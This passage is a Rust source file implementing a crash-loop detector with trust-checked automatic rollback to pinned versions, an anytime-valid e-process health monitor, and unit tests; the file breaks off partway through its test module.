//! bd-2yc4: Crash-loop detector with automatic rollback.
//!
//! Monitors connector crash frequency within a sliding window. When the
//! threshold is exceeded, triggers automatic rollback to a known-good
//! pinned version. Rollback targets must pass trust policy.

use std::collections::BTreeMap;

use serde::{Deserialize, Serialize};

use crate::push_bounded;

const DEFAULT_MAX_INCIDENTS: usize = 4096;
const MAX_CRASH_TIMESTAMPS_PER_CONNECTOR: usize = 128;

/// Configuration for crash-loop detection thresholds.
#[derive(Debug, Clone)]
pub struct CrashLoopConfig {
    /// Maximum crashes allowed within the sliding window.
    pub max_crashes: u32,
    /// Sliding window duration in seconds.
    pub window_secs: u64,
    /// Cooldown after rollback before re-detection activates.
    pub cooldown_secs: u64,
}

impl CrashLoopConfig {
    pub fn default_config() -> Self {
        Self {
            max_crashes: 5,
            window_secs: 300,
            cooldown_secs: 60,
        }
    }
}

/// A single crash event recorded by the detector.
#[derive(Debug, Clone)]
pub struct CrashEvent {
    pub connector_id: String,
    pub timestamp: String,
    pub reason: String,
}

/// A pinned known-good version to rollback to.
#[derive(Debug, Clone)]
pub struct KnownGoodPin {
    pub connector_id: String,
    pub version: String,
    pub pin_hash: String,
    pub trusted: bool,
}

/// The outcome of evaluating crash-loop state.
#[derive(Debug, Clone)]
pub struct RollbackDecision {
    pub connector_id: String,
    pub triggered: bool,
    pub crash_count: u32,
    pub window_secs: u64,
    pub rollback_target: Option<KnownGoodPin>,
    pub rollback_allowed: bool,
    pub reason: String,
    pub trace_id: String,
    pub timestamp: String,
}

/// Full incident record for audit trail.
#[derive(Debug, Clone)]
pub struct CrashLoopIncident {
    pub connector_id: String,
    pub crash_events: Vec<CrashEvent>,
    pub decision: RollbackDecision,
    pub trace_id: String,
}

/// Error codes for crash-loop detection.
///
/// - `CLD_THRESHOLD_EXCEEDED`
/// - `CLD_NO_KNOWN_GOOD`
/// - `CLD_PIN_UNTRUSTED`
/// - `CLD_COOLDOWN_ACTIVE`
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CrashLoopError {
    ThresholdExceeded {
        connector_id: String,
        count: u32,
        window_secs: u64,
    },
    NoKnownGood {
        connector_id: String,
    },
    PinUntrusted {
        connector_id: String,
        version: String,
    },
    PinConnectorMismatch {
        expected_connector: String,
        pin_connector: String,
    },
    CooldownActive {
        connector_id: String,
        remaining_secs: u64,
    },
}

impl CrashLoopError {
    pub fn code(&self) -> &'static str {
        match self {
            Self::ThresholdExceeded { .. } => "CLD_THRESHOLD_EXCEEDED",
            Self::NoKnownGood { .. } => "CLD_NO_KNOWN_GOOD",
            Self::PinUntrusted { .. } => "CLD_PIN_UNTRUSTED",
            Self::PinConnectorMismatch { .. } => "CLD_PIN_CONNECTOR_MISMATCH",
            Self::CooldownActive { .. } => "CLD_COOLDOWN_ACTIVE",
        }
    }
}

impl std::fmt::Display for CrashLoopError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::ThresholdExceeded {
                connector_id,
                count,
                window_secs,
            } => {
                write!(
                    f,
                    "CLD_THRESHOLD_EXCEEDED: {connector_id} crashed {count} times in {window_secs}s"
                )
            }
            Self::NoKnownGood { connector_id } => {
                write!(f, "CLD_NO_KNOWN_GOOD: no known-good pin for {connector_id}")
            }
            Self::PinUntrusted {
                connector_id,
                version,
            } => {
                write!(
                    f,
                    "CLD_PIN_UNTRUSTED: pin {version} for {connector_id} is untrusted"
                )
            }
            Self::PinConnectorMismatch {
                expected_connector,
                pin_connector,
            } => {
                write!(
                    f,
                    "CLD_PIN_CONNECTOR_MISMATCH: expected {expected_connector}, got pin for {pin_connector}"
                )
            }
            Self::CooldownActive {
                connector_id,
                remaining_secs,
            } => {
                write!(
                    f,
                    "CLD_COOLDOWN_ACTIVE: {connector_id} in cooldown for {remaining_secs}s"
                )
            }
        }
    }
}

/// Crash-loop detector maintaining sliding window state.
pub struct CrashLoopDetector {
    config: CrashLoopConfig,
    max_incidents: usize,
    /// Crash timestamps keyed by connector ID.
    crash_times_by_connector: BTreeMap<String, Vec<u64>>,
    /// Epoch second when last rollback occurred, keyed by connector ID.
    last_rollback_epoch_by_connector: BTreeMap<String, u64>,
    pub incidents: Vec<CrashLoopIncident>,
}

impl CrashLoopDetector {
    pub fn new(config: CrashLoopConfig) -> Self {
        Self::with_incident_capacity(config, DEFAULT_MAX_INCIDENTS)
    }

    pub fn with_incident_capacity(config: CrashLoopConfig, max_incidents: usize) -> Self {
        Self {
            config,
            max_incidents: max_incidents.max(1),
            crash_times_by_connector: BTreeMap::new(),
            last_rollback_epoch_by_connector: BTreeMap::new(),
            incidents: Vec::new(),
        }
    }

    fn push_incident(&mut self, incident: CrashLoopIncident) {
        let cap = self.max_incidents;
        push_bounded(&mut self.incidents, incident, cap);
    }

    /// Record a crash event. Returns the current crash count within the window.
    pub fn record_crash(&mut self, event: &CrashEvent, epoch_secs: u64) -> u32 {
        let times = match self.crash_times_by_connector.get_mut(&event.connector_id) {
            Some(times) => times,
            None => self
                .crash_times_by_connector
                .entry(event.connector_id.clone())
                .or_default(),
        };
        // A backwards clock can leave future crashes among the retained
        // entries. Only that case needs a recount after FIFO eviction.
        let cutoff = epoch_secs.saturating_sub(self.config.window_secs);
        let mut has_future = false;
        times.retain(|&t| {
            has_future |= t > epoch_secs;
            t >= cutoff
        });
        push_bounded(times, epoch_secs, MAX_CRASH_TIMESTAMPS_PER_CONNECTOR);
        let count = if has_future {
            times.iter().filter(|&&t| t <= epoch_secs).count()
        } else {
            times.len()
        };
        u32::try_from(count).unwrap_or(u32::MAX)
    }

    fn count_in_window(&self, times: &[u64], now: u64) -> u32 {
        let cutoff = now.saturating_sub(self.config.window_secs);
        let count = times.iter().filter(|&&t| t >= cutoff && t <= now).count();
        u32::try_from(count).unwrap_or(u32::MAX)
    }

    /// Count crashes across all connectors within the sliding window ending at `now`.
    pub fn crashes_in_window(&self, now: u64) -> u32 {
        self.crash_times_by_connector
            .values()
            .fold(0_u32, |acc, times| {
                acc.saturating_add(self.count_in_window(times, now))
            })
    }

    /// Count crashes for a single connector within the sliding window ending at `now`.
    ///
    /// The window is `[now - window_secs, now]` inclusive on both ends: a
    /// crash recorded with a FUTURE epoch (clock skew, adversarial input)
    /// must not inflate a past window's count and spuriously trigger a
    /// rollback.
    pub fn crashes_in_window_for(&self, connector_id: &str, now: u64) -> u32 {
        self.crash_times_by_connector
            .get(connector_id)
            .map_or(0, |times| self.count_in_window(times, now))
    }

    /// Check if the crash-loop threshold is exceeded for any connector at time `now`.
    pub fn is_looping(&self, now: u64) -> bool {
        self.crash_times_by_connector
            .values()
            .any(|times| self.count_in_window(times, now) >= self.config.max_crashes)
    }

    /// Check if the crash-loop threshold is exceeded for a connector at time `now`.
    pub fn is_looping_for(&self, connector_id: &str, now: u64) -> bool {
        self.crashes_in_window_for(connector_id, now) >= self.config.max_crashes
    }

    /// Check if any connector is still in cooldown at time `now`.
    pub fn in_cooldown(&self, now: u64) -> bool {
        self.last_rollback_epoch_by_connector
            .values()
            .any(|last| now <= last.saturating_add(self.config.cooldown_secs))
    }

    /// Check if cooldown is still active for a connector at time `now`.
    pub fn in_cooldown_for(&self, connector_id: &str, now: u64) -> bool {
        let Some(last_rollback_epoch) = self.last_rollback_epoch_by_connector.get(connector_id)
        else {
            return false;
        };
        let cooldown_end = last_rollback_epoch.saturating_add(self.config.cooldown_secs);
        now <= cooldown_end
    }

    /// Remaining cooldown seconds across all connectors (0 if none in cooldown).
    pub fn cooldown_remaining(&self, now: u64) -> u64 {
        self.last_rollback_epoch_by_connector
            .values()
            .map(|last| {
                last.saturating_add(self.config.cooldown_secs)
                    .saturating_sub(now)
            })
            .max()
            .unwrap_or(0)
    }

    /// Remaining cooldown seconds for a connector (0 if not in cooldown).
    pub fn cooldown_remaining_for(&self, connector_id: &str, now: u64) -> u64 {
        self.last_rollback_epoch_by_connector
            .get(connector_id)
            .map_or(0, |last_rollback_epoch| {
                last_rollback_epoch
                    .saturating_add(self.config.cooldown_secs)
                    .saturating_sub(now)
            })
    }

    /// Evaluate whether rollback should be triggered and produce a decision.
    ///
    /// INV-CLD-THRESHOLD: Only fires when threshold exceeded.
    /// INV-CLD-ROLLBACK-AUTO: Rollback is automatic when triggered.
    /// INV-CLD-TRUST-POLICY: Untrusted pins are rejected.
    /// INV-CLD-AUDIT: Every evaluation produces an incident record.
    pub fn evaluate(
        &mut self,
        connector_id: &str,
        crash_events: &[CrashEvent],
        pin: Option<&KnownGoodPin>,
        now: u64,
        trace_id: &str,
        timestamp: &str,
    ) -> Result<RollbackDecision, CrashLoopError> {
        let crash_count = self.crashes_in_window_for(connector_id, now);
        let connector_events: Vec<CrashEvent> = crash_events
            .iter()
            .filter(|event| event.connector_id == connector_id)
            .cloned()
            .collect();

        // INV-CLD-THRESHOLD: Only act if threshold exceeded
        if crash_count < self.config.max_crashes {
            let decision = RollbackDecision {
                connector_id: connector_id.to_string(),
                triggered: false,
                crash_count,
                window_secs: self.config.window_secs,
                rollback_target: None,
                rollback_allowed: false,
                reason: "below threshold".into(),
                trace_id: trace_id.to_string(),
                timestamp: timestamp.to_string(),
            };
            let incident = CrashLoopIncident {
                connector_id: connector_id.to_string(),
                crash_events: connector_events,
                decision: decision.clone(),
                trace_id: trace_id.to_string(),
            };
            self.push_incident(incident);
            return Ok(decision);
        }

        // Check cooldown
        if self.in_cooldown_for(connector_id, now) {
            let remaining = self.cooldown_remaining_for(connector_id, now);
            let decision = RollbackDecision {
                connector_id: connector_id.to_string(),
                triggered: true,
                crash_count,
                window_secs: self.config.window_secs,
                rollback_target: None,
                rollback_allowed: false,
                reason: format!("cooldown active, {remaining}s remaining"),
                trace_id: trace_id.to_string(),
                timestamp: timestamp.to_string(),
            };
            let incident = CrashLoopIncident {
                connector_id: connector_id.to_string(),
                crash_events: connector_events,
                decision,
                trace_id: trace_id.to_string(),
            };
            self.push_incident(incident);
            return Err(CrashLoopError::CooldownActive {
                connector_id: connector_id.to_string(),
                remaining_secs: remaining,
            });
        }

        // INV-CLD-ROLLBACK-AUTO: must have a known-good pin
        let pin = match pin {
            Some(p) => p,
            None => {
                let decision = RollbackDecision {
                    connector_id: connector_id.to_string(),
                    triggered: true,
                    crash_count,
                    window_secs: self.config.window_secs,
                    rollback_target: None,
                    rollback_allowed: false,
                    reason: "no known-good pin available".into(),
                    trace_id: trace_id.to_string(),
                    timestamp: timestamp.to_string(),
                };
                let incident = CrashLoopIncident {
                    connector_id: connector_id.to_string(),
                    crash_events: connector_events,
                    decision,
                    trace_id: trace_id.to_string(),
                };
                self.push_incident(incident);
                return Err(CrashLoopError::NoKnownGood {
                    connector_id: connector_id.to_string(),
                });
            }
        };

        if pin.connector_id != connector_id {
            let decision = RollbackDecision {
                connector_id: connector_id.to_string(),
                triggered: true,
                crash_count,
                window_secs: self.config.window_secs,
                rollback_target: Some(pin.clone()),
                rollback_allowed: false,
                reason: format!(
                    "known-good pin targets connector '{}', expected '{}'",
                    pin.connector_id, connector_id
                ),
                trace_id: trace_id.to_string(),
                timestamp: timestamp.to_string(),
            };
            let incident = CrashLoopIncident {
                connector_id: connector_id.to_string(),
                crash_events: connector_events,
                decision,
                trace_id: trace_id.to_string(),
            };
            self.push_incident(incident);
            return Err(CrashLoopError::PinConnectorMismatch {
                expected_connector: connector_id.to_string(),
                pin_connector: pin.connector_id.clone(),
            });
        }

        // INV-CLD-TRUST-POLICY: rollback target must be trusted
        if !pin.trusted {
            let decision = RollbackDecision {
                connector_id: connector_id.to_string(),
                triggered: true,
                crash_count,
                window_secs: self.config.window_secs,
                rollback_target: Some(pin.clone()),
                rollback_allowed: false,
                reason: format!("pin {} is untrusted", pin.version),
                trace_id: trace_id.to_string(),
                timestamp: timestamp.to_string(),
            };
            let incident = CrashLoopIncident {
                connector_id: connector_id.to_string(),
                crash_events: connector_events,
                decision,
                trace_id: trace_id.to_string(),
            };
            self.push_incident(incident);
            return Err(CrashLoopError::PinUntrusted {
                connector_id: connector_id.to_string(),
                version: pin.version.clone(),
            });
        }

        // All checks pass — automatic rollback
        self.last_rollback_epoch_by_connector
            .insert(connector_id.to_string(), now);
        // Clear only this connector's crash window after rollback.
        self.crash_times_by_connector.remove(connector_id);

        let decision = RollbackDecision {
            connector_id: connector_id.to_string(),
            triggered: true,
            crash_count,
            window_secs: self.config.window_secs,
            rollback_target: Some(pin.clone()),
            rollback_allowed: true,
            reason: format!("CLD_THRESHOLD_EXCEEDED: rolling back to {}", pin.version),
            trace_id: trace_id.to_string(),
            timestamp: timestamp.to_string(),
        };
        let incident = CrashLoopIncident {
            connector_id: connector_id.to_string(),
            crash_events: connector_events,
            decision: decision.clone(),
            trace_id: trace_id.to_string(),
        };
        self.push_incident(incident);
        Ok(decision)
    }
}

pub const E_PROCESS_HEALTH_SCHEMA: &str = "franken-node/e-process-health-monitor/v1";
const MIN_E_PROCESS_WEALTH: f64 = 1e-300;
const MAX_E_PROCESS_WEALTH: f64 = 1e300;

/// Configuration for the anytime-valid e-process canary / post-rollback monitor.
///
/// Uses Ville's inequality ($\mathbb{P}(\exists t \ge 1 : E_t \ge 1/\alpha) \le \alpha$)
/// over Bernoulli crash indicators $X_t \in \{0, 1\}$ to certify sustained post-rollback
/// health (`E_ok >= 1/alpha` after at least `min_healthy_probes` runs) or reject a
/// degraded candidate (`E_deg >= 1/alpha`) under arbitrary optional stopping.
#[derive(Debug, Clone, Copy, PartialEq, Serialize, Deserialize)]
pub struct EProcessConfig {
    /// Baseline healthy crash rate $p_0 \in (0, 1)$.
    pub p0_healthy_crash_rate: f64,
    /// Degraded crash-loop alternative rate $p_1 \in (p_0, 1)$.
    pub p1_degraded_crash_rate: f64,
    /// Anytime-valid Type-I error level $\alpha \in (0, 1)$; threshold is $1/\alpha$.
    pub alpha: f64,
    /// Minimum consecutive healthy probe runs required alongside $E_t^{\text{ok}} \ge 1/\alpha$.
    pub min_healthy_probes: u32,
}

impl EProcessConfig {
    #[must_use]
    pub const fn default_post_rollback(min_healthy_probes: u32) -> Self {
        Self {
            p0_healthy_crash_rate: 0.01,
            p1_degraded_crash_rate: 0.65,
            alpha: 0.05,
            min_healthy_probes,
        }
    }

    pub fn validate(&self) -> Result<(), String> {
        if !self.p0_healthy_crash_rate.is_finite()
            || self.p0_healthy_crash_rate <= 0.0
            || self.p0_healthy_crash_rate >= 1.0
        {
            return Err("e-process p0_healthy_crash_rate must be finite in (0, 1)".to_string());
        }
        if !self.p1_degraded_crash_rate.is_finite()
            || self.p1_degraded_crash_rate <= self.p0_healthy_crash_rate
            || self.p1_degraded_crash_rate >= 1.0
        {
            return Err("e-process p1_degraded_crash_rate must be finite in (p0, 1)".to_string());
        }
        if !self.alpha.is_finite() || self.alpha <= 0.0 || self.alpha >= 1.0 {
            return Err("e-process alpha must be finite in (0, 1)".to_string());
        }
        if self.min_healthy_probes == 0 {
            return Err("e-process min_healthy_probes must be at least 1".to_string());
        }
        Ok(())
    }

    #[must_use]
    pub fn threshold(&self) -> f64 {
        1.0 / self.alpha
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum EProcessState {
    Observing,
    SustainedHealthCertified,
    DegradedRejected,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct EProcessObservation {
    pub schema_version: String,
    pub release_id: String,
    pub total_runs: u32,
    pub healthy_runs: u32,
    pub consecutive_healthy_runs: u32,
    pub crash_runs: u32,
    pub health_wealth: f64,
    pub degradation_wealth: f64,
    pub rejection_threshold: f64,
    pub alpha: f64,
    pub min_healthy_probes: u32,
    pub state: EProcessState,
}

#[derive(Debug, Clone)]
pub struct EProcessHealthMonitor {
    release_id: String,
    config: EProcessConfig,
    total_runs: u32,
    healthy_runs: u32,
    consecutive_healthy_runs: u32,
    crash_runs: u32,
    health_wealth: f64,
    degradation_wealth: f64,
    state: EProcessState,
}

impl EProcessHealthMonitor {
    pub fn new(release_id: impl Into<String>, config: EProcessConfig) -> Result<Self, String> {
        config.validate()?;
        let release_id = release_id.into();
        if release_id.trim().is_empty() {
            return Err("e-process release_id must not be empty".to_string());
        }
        Ok(Self {
            release_id,
            config,
            total_runs: 0,
            healthy_runs: 0,
            consecutive_healthy_runs: 0,
            crash_runs: 0,
            health_wealth: 1.0,
            degradation_wealth: 1.0,
            state: EProcessState::Observing,
        })
    }

    /// Observe one completed run (`crashed == false` for clean exit, `true` for crash/containment).
    pub fn observe_run(&mut self, crashed: bool) -> EProcessObservation {
        self.total_runs = self.total_runs.saturating_add(1);
        let p0 = self.config.p0_healthy_crash_rate;
        let p1 = self.config.p1_degraded_crash_rate;
        let (health_lr, deg_lr) = if crashed {
            self.crash_runs = self.crash_runs.saturating_add(1);
            self.consecutive_healthy_runs = 0;
            (p0 / p1, p1 / p0)
        } else {
            self.healthy_runs = self.healthy_runs.saturating_add(1);
            self.consecutive_healthy_runs = self.consecutive_healthy_runs.saturating_add(1);
            ((1.0 - p0) / (1.0 - p1), (1.0 - p1) / (1.0 - p0))
        };
        self.health_wealth =
            (self.health_wealth * health_lr).clamp(MIN_E_PROCESS_WEALTH, MAX_E_PROCESS_WEALTH);
        self.degradation_wealth =
            (self.degradation_wealth * deg_lr).clamp(MIN_E_PROCESS_WEALTH, MAX_E_PROCESS_WEALTH);
        let threshold = self.config.threshold();
        if self.degradation_wealth >= threshold {
            self.state = EProcessState::DegradedRejected;
        } else if self.state != EProcessState::DegradedRejected
            && self.health_wealth >= threshold
            && self.consecutive_healthy_runs >= self.config.min_healthy_probes
        {
            self.state = EProcessState::SustainedHealthCertified;
        }
        self.snapshot()
    }

    #[must_use]
    pub fn state(&self) -> EProcessState {
        self.state
    }

    #[must_use]
    pub fn snapshot(&self) -> EProcessObservation {
        EProcessObservation {
            schema_version: E_PROCESS_HEALTH_SCHEMA.to_string(),
            release_id: self.release_id.clone(),
            total_runs: self.total_runs,
            healthy_runs: self.healthy_runs,
            consecutive_healthy_runs: self.consecutive_healthy_runs,
            crash_runs: self.crash_runs,
            health_wealth: self.health_wealth,
            degradation_wealth: self.degradation_wealth,
            rejection_threshold: self.config.threshold(),
            alpha: self.config.alpha,
            min_healthy_probes: self.config.min_healthy_probes,
            state: self.state,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn config() -> CrashLoopConfig {
        CrashLoopConfig {
            max_crashes: 3,
            window_secs: 60,
            cooldown_secs: 30,
        }
    }

    fn crash(id: &str, ts: &str, reason: &str) -> CrashEvent {
        CrashEvent {
            connector_id: id.into(),
            timestamp: ts.into(),
            reason: reason.into(),
        }
    }

    fn trusted_pin() -> KnownGoodPin {
        KnownGoodPin {
            connector_id: "conn-1".into(),
            version: "1.0.0".into(),
            pin_hash: "abc123".into(),
            trusted: true,
        }
    }

    fn untrusted_pin() -> KnownGoodPin {
        KnownGoodPin {
            connector_id: "conn-1".into(),
            version: "0.9.0".into(),
            pin_hash: "bad000".into(),
            trusted: false,
        }
    }

    fn trusted_pin_for(id: &str) -> KnownGoodPin {
        KnownGoodPin {
            connector_id: id.into(),
            version: "1.0.0".into(),
            pin_hash: "abc123".into(),
            trusted: true,
        }
    }

    /// Untrusted pin bound to the right connector, so tests exercise the
    /// trust-policy gate rather than tripping the earlier connector-mismatch
    /// gate.
    fn untrusted_pin_for(id: &str) -> KnownGoodPin {
        KnownGoodPin {
            connector_id: id.into(),
            version: "0.9.0".into(),
            pin_hash: "bad000".into(),
            trusted: false,
        }
    }

    fn record_threshold_crashes(det: &mut CrashLoopDetector, connector_id: &str, start: u64) {
        for offset in 0..3 {
            let ev = crash(connector_id, "t", "oom");
            det.record_crash(&ev, start + offset);
        }
    }

    fn threshold_events(connector_id: &str) -> Vec<CrashEvent> {
        (0..3).map(|_| crash(connector_id, "t", "oom")).collect()
    }

    // ── Test adapters bridging historical call shapes onto the current API ──
    //
    // These tests predate signature changes to the detector. Two distinct
    // legacy `evaluate_rollback` shapes appear in this file, plus a
    // three-argument `record_crash`; the adapters below preserve each call
    // site's intent while routing to the current `evaluate`/`record_crash`.

    /// Legacy shape: `evaluate_rollback(connector, now, trace, &[pins])`
    /// returning a bare decision and selecting a trusted pin for the target
    /// connector from a candidate slate. On the policy-error paths the decision
    /// is still recorded in the incident trail, so we recover it there to keep
    /// callers asserting on the resulting decision fields.
    fn eval_rollback_decision(
        det: &mut CrashLoopDetector,
        connector_id: &str,
        now: u64,
        trace_id: &str,
        pins: &[KnownGoodPin],
    ) -> RollbackDecision {
        let pin = pins
            .iter()
            .find(|p| p.connector_id == connector_id && p.trusted)
            .or_else(|| pins.iter().find(|p| p.connector_id == connector_id))
            .or_else(|| pins.first());
        match det.evaluate(
            connector_id,
            &[],
            pin,
            now,
            trace_id,
            "1970-01-01T00:00:00Z",
        ) {
            Ok(decision) => decision,
            Err(_) => det
                .incidents
                .last()
                .expect("evaluate records an incident on every path")
                .decision
                .clone(),
        }
    }

    /// Legacy shape: `evaluate_rollback(connector, &pin, now, trace)` taking a
    /// single candidate pin and returning a `Result`. Maps onto the current
    /// `evaluate`; the per-call timestamp the legacy form lacked is supplied as
    /// a fixed non-empty value.
    fn eval_rollback_result(
        det: &mut CrashLoopDetector,
        connector_id: &str,
        pin: &KnownGoodPin,
        now: u64,
        trace_id: &str,
    ) -> Result<RollbackDecision, CrashLoopError> {
        det.evaluate(
            connector_id,
            &[],
            Some(pin),
            now,
            trace_id,
            "1970-01-01T00:00:00Z",
        )
    }

    /// Legacy shape: `record_crash(event, epoch, trace)`. The current detector
    /// records by reference and no longer accepts a per-call trace id.
    fn record_crash_traced(det: &mut CrashLoopDetector, event: CrashEvent, epoch_secs: u64) -> u32 {
        det.record_crash(&event, epoch_secs)
    }

    #[test]
    fn below_threshold_no_trigger() {
        let mut det = CrashLoopDetector::new(config());
        let ev = crash("conn-1", "t1", "oom");
        det.record_crash(&ev, 100);
        let result = det.evaluate("conn-1", &[ev], Some(&trusted_pin()), 100, "tr1", "ts1");
        let decision = result.expect("should evaluate");
        assert!(!decision.triggered);
        assert_eq!(decision.crash_count, 1);
    }

    #[test]
    fn at_threshold_triggers_rollback() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        let result = det.evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1");
        let decision = result.expect("should evaluate");
        assert!(decision.triggered);
        assert!(decision.rollback_allowed);
        assert_eq!(decision.crash_count, 3);
    }

    #[test]
    fn no_known_good_errors() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        let result = det.evaluate("conn-1", &events, None, 102, "tr1", "ts1");
        let err = result.unwrap_err();
        assert_eq!(err.code(), "CLD_NO_KNOWN_GOOD");
    }

    #[test]
    fn untrusted_pin_rejected() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        let result = det.evaluate("conn-1", &events, Some(&untrusted_pin()), 102, "tr1", "ts1");
        let err = result.unwrap_err();
        assert_eq!(err.code(), "CLD_PIN_UNTRUSTED");
    }

    #[test]
    fn cooldown_prevents_retrigger() {
        let mut det = CrashLoopDetector::new(config());
        // First loop: trigger rollback
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        let result = det.evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1");
        assert!(result.unwrap().rollback_allowed);

        // Second loop within cooldown
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom again");
            det.record_crash(&ev, 110 + i);
        }
        let events2: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom again")).collect();
        let result2 = det.evaluate("conn-1", &events2, Some(&trusted_pin()), 112, "tr2", "ts2");
        let err = result2.unwrap_err();
        assert_eq!(err.code(), "CLD_COOLDOWN_ACTIVE");
    }

    #[test]
    fn cooldown_expires_allows_retrigger() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        det.evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1")
            .unwrap();

        // After cooldown
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom again");
            det.record_crash(&ev, 200 + i);
        }
        let events2: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom again")).collect();
        let result = det.evaluate("conn-1", &events2, Some(&trusted_pin()), 202, "tr2", "ts2");
        let decision = result.expect("should evaluate");
        assert!(decision.triggered);
        assert!(decision.rollback_allowed);
    }

    #[test]
    fn sliding_window_excludes_old_crashes() {
        let mut det = CrashLoopDetector::new(config());
        // Old crashes outside window
        for i in 0..3 {
            let ev = crash("conn-1", "t", "old");
            det.record_crash(&ev, i);
        }
        // Now = 1000, window = 60s, old crashes at 0-2 are outside
        assert!(!det.is_looping(1000));
        assert_eq!(det.crashes_in_window(1000), 0);
    }

    #[test]
    fn record_crash_returns_count() {
        let mut det = CrashLoopDetector::new(config());
        let ev = crash("conn-1", "t", "oom");
        assert_eq!(det.record_crash(&ev, 100), 1);
        assert_eq!(det.record_crash(&ev, 101), 2);
        assert_eq!(det.record_crash(&ev, 102), 3);
    }

    #[test]
    fn crash_counts_match_arrival_order_after_clock_reversals_and_eviction() {
        let mut detector = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 32,
            window_secs: 60,
            cooldown_secs: 30,
        });
        let mut history: Vec<u64> = Vec::new();
        let event = crash("busy", "t", "oom");
        detector.record_crash(&crash("other", "t", "oom"), 100);
        for now in [0, 60, 59, 61]
            .into_iter()
            .chain((0..400).map(|i| 100 + (i * 13) % 29))
            .chain([160, 161, 99, u64::MAX, 0, u64::MAX - 60])
        {
            history.push(now);
            history.retain(|t| t.saturating_add(60) >= now);
            if history.len() > MAX_CRASH_TIMESTAMPS_PER_CONNECTOR {
                history.remove(0);
            }
            let count = u32::try_from(history.iter().filter(|&&t| t <= now).count()).unwrap();
            let other = u32::from((100..=160).contains(&now));
            assert_eq!(detector.record_crash(&event, now), count);
            assert_eq!(detector.crashes_in_window_for("busy", now), count);
            assert_eq!(detector.crashes_in_window(now), count + other);
            assert_eq!(detector.is_looping(now), count >= 32);
        }
    }

    #[test]
    fn record_crash_bounds_per_connector_timestamps_fifo() {
        let mut det = CrashLoopDetector::new(CrashLoopConfig {
            max_crashes: 3,
            window_secs: u64::MAX,
            cooldown_secs: 30,
        });
        let event = crash("conn-bounded", "t", "oom");

        for epoch_secs in 0..200 {
            det.record_crash(&event, epoch_secs);
        }

        let times = det
            .crash_times_by_connector
            .get("conn-bounded")
            .expect("connector crash timestamps should exist");
        assert_eq!(times.len(), MAX_CRASH_TIMESTAMPS_PER_CONNECTOR);
        assert_eq!(times.first(), Some(&72));
        assert_eq!(times.last(), Some(&199));
        assert!(times.windows(2).all(|pair| pair[0] < pair[1]));
        assert_eq!(
            det.crashes_in_window_for("conn-bounded", 199),
            u32::try_from(MAX_CRASH_TIMESTAMPS_PER_CONNECTOR).unwrap()
        );
    }

    #[test]
    fn incident_audit_trail() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        det.evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1")
            .unwrap();
        assert_eq!(det.incidents.len(), 1);
        assert_eq!(det.incidents[0].trace_id, "tr1");
    }

    #[test]
    fn incident_audit_trail_retains_history_across_rollbacks() {
        let mut det = CrashLoopDetector::new(config());

        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom-1");
            det.record_crash(&ev, 100 + i);
        }
        let events1: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom-1")).collect();
        let first = det
            .evaluate("conn-1", &events1, Some(&trusted_pin()), 102, "tr1", "ts1")
            .expect("first rollback should succeed");
        assert!(first.rollback_allowed);
        assert_eq!(det.incidents.len(), 1);

        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom-2");
            det.record_crash(&ev, 200 + i);
        }
        let events2: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom-2")).collect();
        let second = det
            .evaluate("conn-1", &events2, Some(&trusted_pin()), 202, "tr2", "ts2")
            .expect("second rollback should succeed");
        assert!(second.rollback_allowed);

        assert_eq!(det.incidents.len(), 2);
        assert_eq!(det.incidents[0].trace_id, "tr1");
        assert_eq!(det.incidents[1].trace_id, "tr2");
    }

    #[test]
    fn rollback_clears_crash_window() {
        let mut det = CrashLoopDetector::new(config());
        for i in 0..3 {
            let ev = crash("conn-1", "t", "oom");
            det.record_crash(&ev, 100 + i);
        }
        let events: Vec<_> = (0..3).map(|_| crash("conn-1", "t", "oom")).collect();
        det.evaluate("conn-1", &events, Some(&trusted_pin()), 102, "tr1", "ts1")
            .unwrap();
        // After rollback, crash window should be cleared
        assert_eq!(det.crashes_in_window_for("conn-1", 103), 0);
    }

    #[test]
    fn default_config_values() {
        let c = CrashLoopConfig::default_config();
        assert_eq!(c.max_crashes, 5);
        assert_eq!(c.window_secs, 300);
